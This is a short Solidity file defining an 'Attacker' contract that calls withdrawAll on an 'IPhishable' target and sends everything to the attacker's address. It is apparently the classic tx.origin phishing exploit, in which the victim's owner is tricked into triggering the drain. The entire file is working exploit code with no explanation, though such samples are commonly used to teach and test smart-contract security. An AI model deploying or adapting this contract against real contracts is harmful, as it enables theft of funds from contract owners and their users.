pragma solidity ^0.4.22;

interface IPhishable {
    function withdrawAll(address _recipient) external;
}

contract Attacker {
    IPhishable public target;
    address public attacker;

    constructor(address _target) public {
        target = IPhishable(_target);
        attacker = msg.sender;
    }

    function attack() public {
        target.withdrawAll(attacker);
    }
}
